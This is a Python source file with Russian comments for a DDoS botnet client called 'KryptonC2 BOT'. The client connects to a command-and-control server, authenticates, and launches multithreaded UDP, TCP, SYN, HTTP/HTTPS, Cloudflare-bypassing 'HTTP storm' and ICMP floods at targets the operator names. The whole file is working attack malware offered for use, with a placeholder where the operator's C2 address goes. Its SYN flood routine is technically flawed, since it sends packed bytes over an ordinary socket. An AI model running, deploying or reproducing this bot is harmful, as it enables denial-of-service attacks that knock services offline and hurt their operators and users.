#!/usr/bin/env python3
"""
KryptonC2 BOT - ПОЛНАЯ ВЕРСИЯ
ПОДКЛЮЧАЕТСЯ К C2 И ВЫПОЛНЯЕТ КОМАНДЫ АТАК
"""

import socket
import threading
import time
import random
import struct
import os
import sys
import ssl
import requests
import cloudscraper
from urllib.parse import urlparse
from scapy.all import IP, UDP, Raw, ICMP, send
from scapy.layers.inet import TCP
from icmplib import ping as pig

# ========== КОНФИГУРАЦИЯ (СМЕНИ НА СВОЙ СЕРВЕР) ==========
KRYPTONC2_ADDRESS = "ТВОЙ_IP_СЕРВЕРА"   # СМЕНИ НА IP ГДЕ ЗАПУЩЕН KryptonC2
KRYPTONC2_PORT = 5511                    # ПОРТ ИЗ config.json (cnc_port)
BOT_PASSWORD = "bot_password"            # ПАРОЛЬ, КОТОРЫЙ ТЫ УКАЗАЛ В logins.txt

# ========== ВСПОМОГАТЕЛЬНЫЕ ФУНКЦИИ ==========
def rand_ua():
    """Генерирует случайный User-Agent"""
    base = [
        'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36',
        'Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:121.0) Gecko/20100101 Firefox/121.0',
        'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.0 Safari/605.1.15',
        'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36'
    ]
    return random.choice(base)

def spoofer():
    """Генерирует случайный IP для спуфинга"""
    return f"{random.randint(1,223)}.{random.randint(0,255)}.{random.randint(0,255)}.{random.randint(1,254)}"

# ========== МЕТОДЫ АТАК ==========
def attack_udp(ip, port, secs, size):
    """UDP Flood"""
    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    data = random._urandom(size)
    end_time = time.time() + secs
    while time.time() < end_time:
        try:
            dport = random.randint(1, 65535) if port == 0 else port
            sock.sendto(data, (ip, dport))
        except:
            pass
    sock.close()

def attack_tcp(ip, port, secs, size):
    """TCP Flood"""
    end_time = time.time() + secs
    data = random._urandom(size)
    while time.time() < end_time:
        try:
            sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            sock.settimeout(2)
            sock.connect((ip, port))
            sock.send(data)
            sock.close()
        except:
            pass

def attack_syn(ip, port, secs):
    """SYN Flood"""
    end_time = time.time() + secs
    while time.time() < end_time:
        try:
            sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            sock.settimeout(1)
            sock.connect((ip, port))
            # Отправляем SYN пакет
            sock.send(struct.pack('!HHIIBBHHH', random.randint(1,65535), random.randint(1,65535), 0, 0, 0x02, 0, 0, 0, 0))
            sock.close()
        except:
            pass

def attack_http(ip, port, secs):
    """HTTP GET Flood"""
    url = f"http://{ip}:{port}/"
    end_time = time.time() + secs
    while time.time() < end_time:
        try:
            requests.get(url, headers={'User-Agent': rand_ua()}, timeout=3)
        except:
            pass

def attack_https(ip, port, secs):
    """HTTPS GET Flood"""
    url = f"https://{ip}:{port}/"
    end_time = time.time() + secs
    while time.time() < end_time:
        try:
            requests.get(url, headers={'User-Agent': rand_ua()}, timeout=3, verify=False)
        except:
            pass

def attack_httpstorm(url, port, secs):
    """HTTP Storm через cloudscraper"""
    target = f"{url}:{port}"
    scraper = cloudscraper.create_scraper()
    end_time = time.time() + secs
    while time.time() < end_time:
        try:
            scraper.get(target, headers={'User-Agent': rand_ua()}, timeout=5)
        except:
            pass

def attack_icmp(ip, secs):
    """ICMP Flood"""
    end_time = time.time() + secs
    while time.time() < end_time:
        try:
            pig(ip, count=1, interval=0.1, payload_size=1024)
        except:
            pass

# ========== ОСНОВНОЙ ЦИКЛ БОТА ==========
def main():
    while True:
        try:
            # ПОДКЛЮЧАЕМСЯ К C2
            c2 = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            c2.setsockopt(socket.SOL_SOCKET, socket.SO_KEEPALIVE, 1)
            c2.connect((KRYPTONC2_ADDRESS, KRYPTONC2_PORT))
            
            # АВТОРИЗАЦИЯ
            data = c2.recv(1024).decode()
            if 'Username' in data:
                c2.send('BOT\n'.encode())
            
            data = c2.recv(1024).decode()
            if 'Password' in data:
                c2.send(f'{BOT_PASSWORD}\n'.encode())
            
            print(f"[+] Подключен к C2 {KRYPTONC2_ADDRESS}:{KRYPTONC2_PORT}")
            
            # ОСНОВНОЙ ЦИКЛ ПРИЕМА КОМАНД
            while True:
                try:
                    data = c2.recv(1024).decode().strip()
                    if not data:
                        break
                    
                    args = data.split(' ')
                    cmd = args[0].upper()
                    
                    # UDP FLOOD
                    if cmd == '.UDP' and len(args) >= 6:
                        ip, port, secs, size, threads = args[1], int(args[2]), int(args[3]), int(args[4]), int(args[5])
                        for _ in range(threads):
                            threading.Thread(target=attack_udp, args=(ip, port, secs, size), daemon=True).start()
                        print(f"[ATTACK] UDP {ip}:{port} for {secs}s")
                    
                    # TCP FLOOD
                    elif cmd == '.TCP' and len(args) >= 6:
                        ip, port, secs, size, threads = args[1], int(args[2]), int(args[3]), int(args[4]), int(args[5])
                        for _ in range(threads):
                            threading.Thread(target=attack_tcp, args=(ip, port, secs, size), daemon=True).start()
                        print(f"[ATTACK] TCP {ip}:{port} for {secs}s")
                    
                    # SYN FLOOD
                    elif cmd == '.SYN' and len(args) >= 5:
                        ip, port, secs, threads = args[1], int(args[2]), int(args[3]), int(args[4])
                        for _ in range(threads):
                            threading.Thread(target=attack_syn, args=(ip, port, secs), daemon=True).start()
                        print(f"[ATTACK] SYN {ip}:{port} for {secs}s")
                    
                    # HTTP FLOOD
                    elif cmd == '.HTTP' and len(args) >= 5:
                        ip, port, secs, threads = args[1], int(args[2]), int(args[3]), int(args[4])
                        for _ in range(threads):
                            threading.Thread(target=attack_http, args=(ip, port, secs), daemon=True).start()
                        print(f"[ATTACK] HTTP {ip}:{port} for {secs}s")
                    
                    # HTTPS FLOOD
                    elif cmd == '.HTTPS' and len(args) >= 5:
                        ip, port, secs, threads = args[1], int(args[2]), int(args[3]), int(args[4])
                        for _ in range(threads):
                            threading.Thread(target=attack_https, args=(ip, port, secs), daemon=True).start()
                        print(f"[ATTACK] HTTPS {ip}:{port} for {secs}s")
                    
                    # HTTP STORM
                    elif cmd == '.HTTPSTORM' and len(args) >= 5:
                        url, port, secs, threads = args[1], args[2], int(args[3]), int(args[4])
                        for _ in range(threads):
                            threading.Thread(target=attack_httpstorm, args=(url, port, secs), daemon=True).start()
                        print(f"[ATTACK] HTTPSTORM {url}:{port} for {secs}s")
                    
                    # ICMP FLOOD
                    elif cmd == '.ICMP' and len(args) >= 4:
                        ip, secs, threads = args[1], int(args[2]), int(args[3])
                        for _ in range(threads):
                            threading.Thread(target=attack_icmp, args=(ip, secs), daemon=True).start()
                        print(f"[ATTACK] ICMP {ip} for {secs}s")
                    
                    # PING
                    elif cmd == 'PING':
                        c2.send('PONG\n'.encode())
                        print("[PING] PONG sent")
                    
                except Exception as e:
                    print(f"[ERROR] {e}")
                    break
                    
        except Exception as e:
            print(f"[ERROR] Connection failed: {e}")
            time.sleep(5)
            continue
        
        c2.close()
        time.sleep(5)

if __name__ == '__main__':
    main()
